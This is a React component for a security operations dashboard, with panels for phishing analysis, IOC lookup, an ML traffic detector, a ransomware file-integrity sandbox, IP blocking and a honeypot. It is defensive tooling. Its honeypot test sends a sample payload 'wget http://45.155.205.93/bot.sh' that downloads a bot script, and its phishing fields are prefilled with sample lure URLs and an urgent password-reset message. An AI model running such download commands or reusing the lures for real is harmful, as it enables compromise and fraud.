import React, { useEffect, useState } from 'react';
import {
  FileWarning,
  Globe,
  HardDrive,
  Lock,
  MailWarning,
  Network,
  Radar,
  RefreshCw,
  ShieldAlert,
  Unlock,
} from 'lucide-react';
import { apiFetch } from '../api';
import { UserInfo } from '../types';

interface Props {
  token: string;
  user: UserInfo;
  onRefreshDashboard: () => void;
}

export const SecurityModulesView: React.FC<Props> = ({ token, user, onRefreshDashboard }) => {
  const canMutate = user.role === 'admin' || user.role === 'analyst';

  // Phishing state
  const [phishUrl, setPhishUrl] = useState('http://paypal-verify-login.xyz/auth?session=1');
  const [phishResult, setPhishResult] = useState<any>(null);
  const [emailSender, setEmailSender] = useState('Microsoft Support <alert@gmail.com>');
  const [emailSubject, setEmailSubject] = useState('URGENT: Verify your account immediately');
  const [emailBody, setEmailBody] = useState('Your password expires today. Click here immediately: http://okta-reset-auth.top/login');
  const [emailResult, setEmailResult] = useState<any>(null);

  // FIM & Defense state
  const [fimData, setFimData] = useState<any>(null);
  const [defenseState, setDefenseState] = useState<any>(null);
  const [blockIpInput, setBlockIpInput] = useState('');

  // Threat Intel & Honeypot
  const [iocInput, setIocInput] = useState('194.26.135.72');
  const [iocResult, setIocResult] = useState<any>(null);
  const [honeypotLogs, setHoneypotLogs] = useState<any[]>([]);
  const [liveNet, setLiveNet] = useState<any>(null);
  const [mlResult, setMlResult] = useState<any>(null);
  const [banner, setBanner] = useState('');

  const loadModuleSnapshots = async () => {
    try {
      const [fim, def, hp, net] = await Promise.all([
        apiFetch('/api/modules/fim/scan', {}, token),
        apiFetch('/api/modules/defense/state', {}, token),
        apiFetch<{ logs: any[] }>('/api/modules/honeypot/logs', {}, token),
        apiFetch('/api/modules/network/live', {}, token),
      ]);
      setFimData(fim);
      setDefenseState(def);
      setHoneypotLogs(hp.logs || []);
      setLiveNet(net);
    } catch {
      // handled per action
    }
  };

  useEffect(() => {
    loadModuleSnapshots();
  }, [token]);

  const checkUrl = async () => {
    const res = await apiFetch('/api/modules/phishing/analyze-url', {
      method: 'POST',
      body: JSON.stringify({ url: phishUrl, trigger_pipeline: true }),
    }, token);
    setPhishResult(res);
    onRefreshDashboard();
  };

  const checkEmail = async () => {
    const res = await apiFetch('/api/modules/phishing/analyze-email', {
      method: 'POST',
      body: JSON.stringify({ sender: emailSender, subject: emailSubject, body: emailBody, trigger_pipeline: true }),
    }, token);
    setEmailResult(res);
    onRefreshDashboard();
  };

  const checkIoc = async () => {
    const res = await apiFetch('/api/modules/intel/lookup', {
      method: 'POST',
      body: JSON.stringify({ indicator: iocInput }),
    }, token);
    setIocResult(res);
  };

  const simulateRansomwareFile = async () => {
    if (!canMutate) return;
    await apiFetch('/api/modules/fim/sandbox-test-file', {
      method: 'POST',
      body: JSON.stringify({ filename: 'suspicious_invoice.locked', simulate_encrypted: true }),
    }, token);
    const res = await apiFetch('/api/modules/fim/scan', {}, token);
    setFimData(res);
    setBanner('Created encrypted test artifact in monitored_sandbox and ran FIM/Ransomware quarantine.');
    loadModuleSnapshots();
    onRefreshDashboard();
  };

  const triggerHoneypotTrap = async () => {
    await apiFetch('/api/modules/honeypot/decoy-trap?username=root&payload=wget+http://45.155.205.93/bot.sh', {
      method: 'POST',
    }, token);
    setBanner('HTTP Admin Decoy Trap triggered and logged by Sentinel & Investigator Agents.');
    loadModuleSnapshots();
    onRefreshDashboard();
  };

  const testMlFlow = async (preset: 'ddos' | 'benign') => {
    if (!canMutate) return;
    const payload =
      preset === 'ddos'
        ? {
            source_ip: '103.145.254.19',
            target_asset: 'edge-waf-01',
            packet_rate: 1200,
            byte_rate: 2150,
            dst_port_entropy: 0.9,
            syn_ack_ratio: 8.6,
            failed_auth_count: 1,
            avg_payload_size: 1320,
            unique_dst_ports: 2,
            duration_sec: 40,
            trigger_pipeline: true,
          }
        : {
            source_ip: '10.0.1.25',
            target_asset: 'internal-api',
            packet_rate: 24,
            byte_rate: 115,
            dst_port_entropy: 1.1,
            syn_ack_ratio: 1.05,
            failed_auth_count: 0,
            avg_payload_size: 480,
            unique_dst_ports: 2,
            duration_sec: 12,
            trigger_pipeline: false,
          };
    const res = await apiFetch('/api/modules/network/analyze-flow', {
      method: 'POST',
      body: JSON.stringify(payload),
    }, token);
    setMlResult(res);
    onRefreshDashboard();
  };

  const blockIp = async () => {
    if (!canMutate || !blockIpInput.trim()) return;
    await apiFetch('/api/modules/defense/block-ip', {
      method: 'POST',
      body: JSON.stringify({ ip_address: blockIpInput.trim(), reason: 'Manual SOC block from Defense Console' }),
    }, token);
    setBlockIpInput('');
    loadModuleSnapshots();
    onRefreshDashboard();
  };

  const unblockIp = async (ip: string) => {
    if (!canMutate) return;
    await apiFetch('/api/modules/defense/unblock-ip', {
      method: 'POST',
      body: JSON.stringify({ ip_address: ip, reason: 'Released by SOC' }),
    }, token);
    loadModuleSnapshots();
    onRefreshDashboard();
  };

  return (
    <div className="space-y-4">
      {banner && (
        <div className="rounded-lg bg-cyan-950/60 border border-cyan-500/40 px-4 py-2 text-xs text-cyan-200 flex justify-between items-center">
          <span>{banner}</span>
          <button onClick={() => setBanner('')} className="text-cyan-400 hover:text-white">Dismiss</button>
        </div>
      )}

      {/* Row 1: Phishing Detector + Threat Intelligence */}
      <div className="grid grid-cols-1 lg:grid-cols-2 gap-4">
        <div className="soc-panel rounded-xl p-4 space-y-3">
          <h3 className="text-sm font-semibold text-white flex items-center gap-2">
            <MailWarning className="w-4 h-4 text-amber-400" /> Phishing URL & Email Analyzer
          </h3>
          <div className="flex gap-2">
            <input
              value={phishUrl}
              onChange={(e) => setPhishUrl(e.target.value)}
              className="flex-1 rounded-lg bg-slate-950 border border-slate-700 px-3 py-1.5 text-xs text-slate-100"
              placeholder="Enter URL to inspect..."
            />
            <button
              onClick={checkUrl}
              className="px-3 py-1.5 rounded-lg bg-amber-500 hover:bg-amber-400 text-slate-950 font-semibold text-xs"
            >
              Scan URL
            </button>
          </div>
          {phishResult?.analysis && (
            <div className="rounded-lg bg-slate-950/90 border border-slate-800 p-2.5 text-xs">
              <div className="flex justify-between font-semibold mb-1">
                <span>Verdict: <span className="uppercase text-amber-300">{phishResult.analysis.verdict}</span></span>
                <span>Risk: {phishResult.analysis.risk_score}</span>
              </div>
              <ul className="list-disc list-inside text-slate-400 text-[11px]">
                {(phishResult.analysis.indicators || []).map((ind: string, i: number) => <li key={i}>{ind}</li>)}
              </ul>
            </div>
          )}

          <div className="pt-2 border-t border-slate-800/70 space-y-2">
            <input
              value={emailSender}
              onChange={(e) => setEmailSender(e.target.value)}
              className="w-full rounded bg-slate-950 border border-slate-700 px-2.5 py-1 text-xs"
              placeholder="Sender"
            />
            <input
              value={emailSubject}
              onChange={(e) => setEmailSubject(e.target.value)}
              className="w-full rounded bg-slate-950 border border-slate-700 px-2.5 py-1 text-xs"
              placeholder="Subject"
            />
            <textarea
              rows={2}
              value={emailBody}
              onChange={(e) => setEmailBody(e.target.value)}
              className="w-full rounded bg-slate-950 border border-slate-700 px-2.5 py-1 text-xs"
            />
            <button
              onClick={checkEmail}
              className="px-3 py-1.5 rounded-lg bg-slate-800 hover:bg-slate-700 border border-amber-500/40 text-amber-300 font-semibold text-xs"
            >
              Analyze Email Content
            </button>
            {emailResult?.analysis && (
              <div className="rounded bg-slate-950 border border-slate-800 p-2 text-[11px] text-slate-300">
                Email Verdict: <strong className="uppercase text-amber-300">{emailResult.analysis.verdict}</strong> (Risk {emailResult.analysis.risk_score})
              </div>
            )}
          </div>
        </div>

        <div className="soc-panel rounded-xl p-4 space-y-3">
          <h3 className="text-sm font-semibold text-white flex items-center gap-2">
            <Globe className="w-4 h-4 text-cyan-400" /> Threat Intelligence & ML Flow Inspector
          </h3>
          <div className="flex gap-2">
            <input
              value={iocInput}
              onChange={(e) => setIocInput(e.target.value)}
              className="flex-1 rounded-lg bg-slate-950 border border-slate-700 px-3 py-1.5 text-xs text-slate-100"
              placeholder="IP, Domain, or SHA-256 hash..."
            />
            <button
              onClick={checkIoc}
              className="px-3 py-1.5 rounded-lg bg-cyan-500 hover:bg-cyan-400 text-slate-950 font-semibold text-xs"
            >
              Lookup IOC
            </button>
          </div>
          {iocResult && (
            <div className="rounded-lg bg-slate-950/90 border border-slate-800 p-2.5 text-xs space-y-1">
              <div className="flex justify-between">
                <span className="font-mono text-cyan-300">{iocResult.indicator}</span>
                <span className="uppercase font-semibold text-rose-400">{iocResult.reputation} ({iocResult.confidence}%)</span>
              </div>
              <p className="text-[11px] text-slate-400">Sources: {(iocResult.sources || []).join(', ')}</p>
              <p className="text-[11px] text-slate-300">Tags: {(iocResult.tags || []).join(', ') || 'None'}</p>
            </div>
          )}

          <div className="pt-2 border-t border-slate-800/70 space-y-2">
            <p className="text-xs font-medium text-slate-300 flex items-center gap-1.5">
              <Network className="w-3.5 h-3.5 text-violet-400" /> Hybrid ML Detector (IsolationForest + RF + PyTorch Autoencoder)
            </p>
            <div className="flex gap-2">
              <button
                disabled={!canMutate}
                onClick={() => testMlFlow('ddos')}
                className="px-3 py-1.5 rounded-lg bg-rose-500/20 border border-rose-500/50 hover:bg-rose-500/30 text-rose-200 text-xs font-semibold disabled:opacity-40"
              >
                Test Malicious Flow (DDoS)
              </button>
              <button
                disabled={!canMutate}
                onClick={() => testMlFlow('benign')}
                className="px-3 py-1.5 rounded-lg bg-emerald-500/20 border border-emerald-500/50 hover:bg-emerald-500/30 text-emerald-200 text-xs font-semibold disabled:opacity-40"
              >
                Test Benign Flow
              </button>
            </div>
            {mlResult?.analysis && (
              <div className="rounded bg-slate-950 border border-slate-800 p-2.5 text-[11px] grid grid-cols-2 gap-1.5">
                <div>Class: <strong className="text-cyan-300">{mlResult.analysis.predicted_class}</strong></div>
                <div>Combined Risk: <strong className="text-amber-300">{mlResult.analysis.risk_score}</strong></div>
                <div>IsolationForest: {mlResult.analysis.isolation_anomaly_score}</div>
                <div>PyTorch AE MSE: {mlResult.analysis.autoencoder_recon_error}</div>
              </div>
            )}
          </div>
        </div>
      </div>

      {/* Row 2: FIM & Ransomware Defense + Automated IP Blocking */}
      <div className="grid grid-cols-1 lg:grid-cols-2 gap-4">
        <div className="soc-panel rounded-xl p-4 space-y-3">
          <div className="flex items-center justify-between">
            <h3 className="text-sm font-semibold text-white flex items-center gap-2">
              <HardDrive className="w-4 h-4 text-emerald-400" /> File Integrity (SHA-256) & Ransomware Sandbox
            </h3>
            <div className="flex gap-2">
              <button
                onClick={loadModuleSnapshots}
                className="p-1.5 rounded bg-slate-900 border border-slate-700 hover:border-cyan-400 text-slate-300"
                title="Rescan FIM"
              >
                <RefreshCw className="w-3.5 h-3.5" />
              </button>
              <button
                disabled={!canMutate}
                onClick={simulateRansomwareFile}
                className="px-2.5 py-1 rounded bg-rose-500/20 border border-rose-500/50 text-rose-200 text-xs font-semibold disabled:opacity-40"
              >
                Inject High-Entropy File
              </button>
            </div>
          </div>

          <div className="space-y-1.5 max-h-48 overflow-y-auto">
            {(fimData?.files || []).map((f: any) => (
              <div key={f.file_path} className="flex items-center justify-between rounded bg-slate-950 border border-slate-800 px-3 py-1.5 text-xs">
                <div>
                  <span className="font-mono text-slate-200">{f.file_path}</span>
                  <div className="text-[10px] text-slate-500 font-mono">SHA-256: {f.sha256_hash?.slice(0, 20)}... | Entropy: {f.entropy}</div>
                </div>
                <span className={`text-[10px] uppercase px-2 py-0.5 rounded font-semibold ${
                  f.status === 'verified' ? 'bg-emerald-500/15 text-emerald-300' : 'bg-rose-500/20 text-rose-300'
                }`}>
                  {f.status}
                </span>
              </div>
            ))}
          </div>

          <div className="pt-2 border-t border-slate-800/70">
            <p className="text-xs font-semibold text-slate-300 mb-1.5 flex items-center gap-1.5">
              <FileWarning className="w-3.5 h-3.5 text-rose-400" /> Quarantined Files ({defenseState?.quarantined_files?.length || 0})
            </p>
            <div className="space-y-1 max-h-32 overflow-y-auto">
              {(defenseState?.quarantined_files || []).map((q: any) => (
                <div key={q.id} className="flex items-center justify-between text-[11px] bg-slate-950/90 border border-rose-900/40 rounded px-2.5 py-1">
                  <span className="font-mono text-rose-200">{q.original_path} (entropy {q.entropy})</span>
                  <span className="text-slate-400">{q.status}</span>
                </div>
              ))}
            </div>
          </div>
        </div>

        <div className="soc-panel rounded-xl p-4 space-y-3">
          <div className="flex items-center justify-between">
            <h3 className="text-sm font-semibold text-white flex items-center gap-2">
              <ShieldAlert className="w-4 h-4 text-rose-400" /> Automated IP Defense & Honeypot Decoy
            </h3>
            <button
              onClick={triggerHoneypotTrap}
              className="px-2.5 py-1 rounded bg-violet-500/20 border border-violet-500/40 text-violet-200 text-xs font-semibold flex items-center gap-1"
            >
              <Radar className="w-3.5 h-3.5" /> Test Decoy Trap
            </button>
          </div>

          <div className="flex gap-2">
            <input
              value={blockIpInput}
              onChange={(e) => setBlockIpInput(e.target.value)}
              placeholder="IP address to block (e.g. 203.0.113.99)"
              className="flex-1 rounded-lg bg-slate-950 border border-slate-700 px-3 py-1.5 text-xs"
            />
            <button
              disabled={!canMutate}
              onClick={blockIp}
              className="px-3 py-1.5 rounded-lg bg-rose-500 hover:bg-rose-400 text-slate-950 font-semibold text-xs flex items-center gap-1 disabled:opacity-40"
            >
              <Lock className="w-3.5 h-3.5" /> Block IP
            </button>
          </div>

          <div className="space-y-1.5 max-h-36 overflow-y-auto">
            {(defenseState?.blocked_ips || []).filter((b: any) => b.active).map((b: any) => (
              <div key={b.id} className="flex items-center justify-between rounded bg-slate-950 border border-slate-800 px-3 py-1.5 text-xs">
                <div>
                  <span className="font-mono text-rose-300 font-semibold">{b.ip_address}</span>
                  <p className="text-[10px] text-slate-400">{b.reason}</p>
                </div>
                {canMutate && (
                  <button
                    onClick={() => unblockIp(b.ip_address)}
                    className="text-[11px] px-2 py-0.5 rounded bg-slate-800 hover:bg-slate-700 text-slate-300 flex items-center gap-1"
                  >
                    <Unlock className="w-3 h-3" /> Unblock
                  </button>
                )}
              </div>
            ))}
          </div>

          <div className="pt-2 border-t border-slate-800/70">
            <p className="text-xs font-semibold text-slate-300 mb-1.5">Recent Honeypot Captures ({honeypotLogs.length})</p>
            <div className="space-y-1 max-h-32 overflow-y-auto">
              {honeypotLogs.slice(0, 6).map((h) => (
                <div key={h.id} className="rounded bg-slate-950 border border-violet-900/40 px-2.5 py-1 text-[11px]">
                  <span className="text-violet-300 font-semibold">{h.service}</span> ← <span className="font-mono">{h.attacker_ip}</span> | user={h.username_tried}
                </div>
              ))}
            </div>
          </div>
        </div>
      </div>

      {/* Row 3: Live Host Connections */}
      {liveNet && (
        <div className="soc-panel rounded-xl p-4">
          <div className="flex items-center justify-between mb-2">
            <h3 className="text-sm font-semibold text-white">Live Host Network Connections (psutil)</h3>
            <span className="text-xs text-slate-400">
              Inspected: {liveNet.total_inspected} | Flagged: {liveNet.suspicious_connections} | Sent: {liveNet.bytes_sent_mb} MB | Recv: {liveNet.bytes_recv_mb} MB
            </span>
          </div>
          <div className="overflow-x-auto max-h-48">
            <table className="w-full text-xs text-left">
              <thead className="text-slate-400 border-b border-slate-800">
                <tr>
                  <th className="py-1.5">PID</th>
                  <th className="py-1.5">State</th>
                  <th className="py-1.5">Local</th>
                  <th className="py-1.5">Remote</th>
                  <th className="py-1.5">Flag</th>
                </tr>
              </thead>
              <tbody className="divide-y divide-slate-800/40 font-mono text-[11px]">
                {liveNet.connections.slice(0, 12).map((c: any, idx: number) => (
                  <tr key={idx}>
                    <td className="py-1 text-slate-400">{c.pid ?? '-'}</td>
                    <td className="py-1 text-cyan-300">{c.status}</td>
                    <td className="py-1">{c.local_address}</td>
                    <td className="py-1">{c.remote_address}</td>
                    <td className="py-1">
                      {c.flagged ? <span className="text-rose-400 font-semibold">FLAGGED</span> : <span className="text-emerald-400">OK</span>}
                    </td>
                  </tr>
                ))}
              </tbody>
            </table>
          </div>
        </div>
      )}
    </div>
  );
};
